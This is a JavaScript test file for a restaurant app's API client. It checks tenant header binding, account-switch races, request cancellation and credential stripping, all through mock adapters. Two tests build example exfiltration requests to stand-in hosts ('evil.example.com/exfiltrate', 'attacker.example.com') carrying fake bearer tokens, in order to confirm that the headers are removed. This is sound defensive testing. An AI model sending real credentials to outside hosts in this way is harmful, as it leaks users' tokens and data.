/**
 * SmartServe — Phase 2.3 Tenant-Scoped API & Request-Race Tests (Section 22)
 *
 * Deterministically tests all 10 required scenarios using deferred promises and
 * a custom Axios adapter (zero live network required):
 *  1. Request initiated for Restaurant A is never sent with Restaurant B's header.
 *  2. Switching workspace while token retrieval is pending (stale generation rejected).
 *  3. Switching account while token retrieval is pending (AUTH_IDENTITY_CHANGED).
 *  4. Delayed response from Restaurant A after entering Restaurant B is discarded.
 *  5. Request cancellation via AbortController aborts in-flight tenant calls.
 *  6. Explicit tenant-scoped headers remain bound to the captured restaurantId.
 *  7. Account-level requests omit X-Restaurant-Id even when a restaurant is active.
 *  8. External-origin requests strip Authorization, X-Restaurant-Id, and Idempotency-Key.
 *  9. Caller-supplied config.baseURL override is blocked from receiving credentials.
 * 10. Request started under old account cannot attach new account's token (JWT sub check).
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { createServer } from 'vite';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const frontendRoot = path.resolve(__dirname, '..');

const RESTAURANT_A = '11111111-1111-4111-8111-111111111111';
const RESTAURANT_B = '22222222-2222-4222-8222-222222222222';
const USER_A = 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa';
const USER_B = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb';

const makeJwt = (sub, sessionId = 'sess-1') => {
  const h = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
  const p = Buffer.from(JSON.stringify({ sub, session_id: sessionId })).toString('base64url');
  return `${h}.${p}.sig`;
};

const createDeferred = () => {
  let resolve;
  let reject;
  const promise = new Promise((res, rej) => {
    resolve = res;
    reject = rej;
  });
  return { promise, resolve, reject };
};

let vite;

test.before(async () => {
  vite = await createServer({
    root: frontendRoot,
    envDir: os.tmpdir(),
    ssr: { external: ['react', 'react-dom'] },
    server: { middlewareMode: true },
    appType: 'custom',
    logLevel: 'silent',
  });
});

test.after(async () => {
  await vite.close();
});

test('T1-T5: Initiation-time tenant binding, pending-token workspace/account switches, delayed response discard, and AbortController cancellation', async () => {
  const {
    apiClient,
    registerRestaurantIdProvider,
    registerAuthIdentityProvider,
    setAccessTokenProviderForTests,
  } = await vite.ssrLoadModule('/src/services/apiClient.js');
  const { createTenantApiClient } = await vite.ssrLoadModule('/src/services/tenantApiClient.js');

  let currentRestaurantId = RESTAURANT_A;
  let currentIdentity = { userId: USER_A, sessionId: 'sess-a1' };
  let workspaceGen = 1;

  const unregRest = registerRestaurantIdProvider(() => currentRestaurantId);
  const unregAuth = registerAuthIdentityProvider(() => currentIdentity);

  try {
    // 1. Request initiated for Restaurant A is never sent with Restaurant B's header
    const captured = [];
    const tokenDeferred1 = createDeferred();
    setAccessTokenProviderForTests(() => tokenDeferred1.promise);

    const mockAdapter = async (config) => {
      captured.push({
        url: config.url,
        headers: { ...config.headers },
      });
      return { data: { ok: true, restaurantHeader: config.headers['X-Restaurant-Id'] }, status: 200, statusText: 'OK', headers: {}, config };
    };

    const reqAPromise = apiClient.get('/orders', { adapter: mockAdapter });
    // Switch global restaurant to B BEFORE token resolves
    currentRestaurantId = RESTAURANT_B;
    tokenDeferred1.resolve(makeJwt(USER_A, 'sess-a1'));
    await reqAPromise;
    assert.equal(
      captured.at(-1).headers['X-Restaurant-Id'],
      RESTAURANT_A,
      'Request initiated under Restaurant A must keep Restaurant A header even after switching to B while token is pending'
    );

    // 2. Switching workspace while token retrieval is pending rejects stale tenantApiClient response
    currentRestaurantId = RESTAURANT_A;
    workspaceGen = 10;
    const tokenDeferred2 = createDeferred();
    setAccessTokenProviderForTests(() => tokenDeferred2.promise);

    const tenantA = createTenantApiClient({
      restaurantId: RESTAURANT_A,
      getWorkspaceGen: () => workspaceGen,
      expectedWorkspaceGen: 10,
      client: apiClient,
    });

    const tenantReqPending = tenantA.get('/restaurants/current', { adapter: mockAdapter });
    // Workspace switches to B (generation increments) before token resolves
    currentRestaurantId = RESTAURANT_B;
    workspaceGen = 11;
    tokenDeferred2.resolve(makeJwt(USER_A, 'sess-a1'));

    await assert.rejects(
      tenantReqPending,
      (err) => err?.code === 'WORKSPACE_CHANGED',
      'Tenant-scoped request must reject with WORKSPACE_CHANGED when workspace changes while token is pending'
    );

    // 3. Switching account while token retrieval is pending rejects with AUTH_IDENTITY_CHANGED before adapter runs
    const tokenDeferred3 = createDeferred();
    setAccessTokenProviderForTests(() => tokenDeferred3.promise);
    const adapterCallsBefore = captured.length;
    currentIdentity = { userId: USER_A, sessionId: 'sess-a1' };
    currentRestaurantId = RESTAURANT_A;

    const reqDuringAccountSwitch = apiClient.get('/orders', { adapter: mockAdapter });
    // Account changes to User B before token resolves
    currentIdentity = { userId: USER_B, sessionId: 'sess-b1' };
    tokenDeferred3.resolve(makeJwt(USER_B, 'sess-b1'));

    await assert.rejects(
      reqDuringAccountSwitch,
      (err) => err?.code === 'AUTH_IDENTITY_CHANGED',
      'Request initiated under User A must fail closed when account switches to User B while token is pending'
    );
    assert.equal(captured.length, adapterCallsBefore, 'Adapter must never be called after identity switch');

    // 4. Delayed response from Restaurant A after entering Restaurant B is discarded by tenantApiClient
    currentIdentity = { userId: USER_A, sessionId: 'sess-a1' };
    setAccessTokenProviderForTests(async () => makeJwt(USER_A, 'sess-a1'));
    workspaceGen = 20;
    const delayedResponse = createDeferred();

    const tenantADelayed = createTenantApiClient({
      restaurantId: RESTAURANT_A,
      getWorkspaceGen: () => workspaceGen,
      expectedWorkspaceGen: 20,
      client: apiClient,
    });

    const inFlightA = tenantADelayed.get('/orders', {
      adapter: async (config) => {
        await delayedResponse.promise;
        return { data: { orders: ['stale-A'] }, status: 200, statusText: 'OK', headers: {}, config };
      },
    });

    // User switches to Restaurant B
    workspaceGen = 21;
    delayedResponse.resolve();

    await assert.rejects(
      inFlightA,
      (err) => err?.code === 'WORKSPACE_CHANGED',
      'Delayed Restaurant A response must be rejected after entering Restaurant B'
    );

    // 5. AbortController cancellation aborts in-flight tenant request
    workspaceGen = 30;
    const controller = new AbortController();
    const tenantAbort = createTenantApiClient({
      restaurantId: RESTAURANT_A,
      getWorkspaceGen: () => workspaceGen,
      expectedWorkspaceGen: 30,
      signal: controller.signal,
      client: apiClient,
    });

    const abortableReq = tenantAbort.get('/orders', {
      adapter: (config) =>
        new Promise((resolve, reject) => {
          if (config.signal?.aborted) {
            const err = new Error('canceled');
            err.code = 'ERR_CANCELED';
            reject(err);
            return;
          }
          config.signal?.addEventListener('abort', () => {
            const err = new Error('canceled');
            err.code = 'ERR_CANCELED';
            reject(err);
          });
        }),
    });

    controller.abort();
    await assert.rejects(
      abortableReq,
      (err) => err?.code === 'ERR_CANCELED',
      'AbortController must cancel in-flight tenant request cleanly'
    );
  } finally {
    setAccessTokenProviderForTests(null);
    unregRest();
    unregAuth();
  }
});

test('T6-T10: Explicit tenant headers, account-level omission, external-origin & baseURL credential stripping, and JWT sub mismatch guard', async () => {
  const {
    apiClient,
    registerRestaurantIdProvider,
    registerAuthIdentityProvider,
    setAccessTokenProviderForTests,
  } = await vite.ssrLoadModule('/src/services/apiClient.js');
  const { createTenantApiClient } = await vite.ssrLoadModule('/src/services/tenantApiClient.js');

  let currentRestaurantId = RESTAURANT_B;
  let currentIdentity = { userId: USER_A, sessionId: 'sess-a1' };

  const unregRest = registerRestaurantIdProvider(() => currentRestaurantId);
  const unregAuth = registerAuthIdentityProvider(() => currentIdentity);
  setAccessTokenProviderForTests(async () => makeJwt(USER_A, 'sess-a1'));

  const captured = [];
  const mockAdapter = async (config) => {
    captured.push({ url: config.url, baseURL: config.baseURL, headers: { ...config.headers } });
    return { data: { ok: true }, status: 200, statusText: 'OK', headers: {}, config };
  };

  try {
    // 6. Explicit tenant-scoped client sends bound restaurantId regardless of global activeRestaurantId
    const tenantA = createTenantApiClient({
      restaurantId: RESTAURANT_A,
      getWorkspaceGen: () => 1,
      expectedWorkspaceGen: 1,
      client: apiClient,
    });
    await tenantA.get('/restaurants/current', { adapter: mockAdapter });
    assert.equal(captured.at(-1).headers['X-Restaurant-Id'], RESTAURANT_A);
    assert.ok(String(captured.at(-1).headers.Authorization || '').startsWith('Bearer '));

    // 7. Account-level requests omit X-Restaurant-Id even when a restaurant is active
    for (const pathUrl of ['/me', '/health', '/restaurants/onboard']) {
      await apiClient.get(pathUrl, { adapter: mockAdapter });
      assert.equal(
        captured.at(-1).headers['X-Restaurant-Id'],
        undefined,
        `Account-level path ${pathUrl} must omit X-Restaurant-Id`
      );
    }
    await apiClient.get('/custom-account-op', { accountScoped: true, adapter: mockAdapter });
    assert.equal(captured.at(-1).headers['X-Restaurant-Id'], undefined);

    // 8. External-origin requests strip Authorization, X-Restaurant-Id, and Idempotency-Key (all case variants)
    await apiClient.get('https://evil.example.com/exfiltrate', {
      adapter: mockAdapter,
      headers: {
        authorization: 'Bearer leak',
        'x-restaurant-id': RESTAURANT_A,
        'Idempotency-Key': 'idem-leak',
      },
    });
    assert.equal(captured.at(-1).headers.Authorization, undefined);
    assert.equal(captured.at(-1).headers.authorization, undefined);
    assert.equal(captured.at(-1).headers['X-Restaurant-Id'], undefined);
    assert.equal(captured.at(-1).headers['x-restaurant-id'], undefined);
    assert.equal(captured.at(-1).headers['Idempotency-Key'], undefined);

    // 9. Caller-supplied config.baseURL override is blocked from receiving credentials
    await apiClient.get('/restaurants/current', {
      baseURL: 'https://attacker.example.com/api',
      adapter: mockAdapter,
      headers: {
        Authorization: 'Bearer pre-supplied',
        'X-Restaurant-Id': RESTAURANT_A,
        'Idempotency-Key': 'idem-123',
      },
    });
    assert.equal(captured.at(-1).headers.Authorization, undefined);
    assert.equal(captured.at(-1).headers['X-Restaurant-Id'], undefined);
    assert.equal(captured.at(-1).headers['Idempotency-Key'], undefined);

    // 10. Request started under User A cannot attach a token whose JWT `sub` belongs to User B
    currentIdentity = { userId: USER_A, sessionId: 'sess-a1' };
    setAccessTokenProviderForTests(async () => makeJwt(USER_B, 'sess-b1'));
    const callsBeforeMismatch = captured.length;

    await assert.rejects(
      apiClient.get('/restaurants/current', { adapter: mockAdapter }),
      (err) => err?.code === 'AUTH_IDENTITY_CHANGED',
      'Token whose JWT sub does not match initiating userId must be rejected'
    );
    assert.equal(captured.length, callsBeforeMismatch);
  } finally {
    setAccessTokenProviderForTests(null);
    unregRest();
    unregAuth();
  }
});
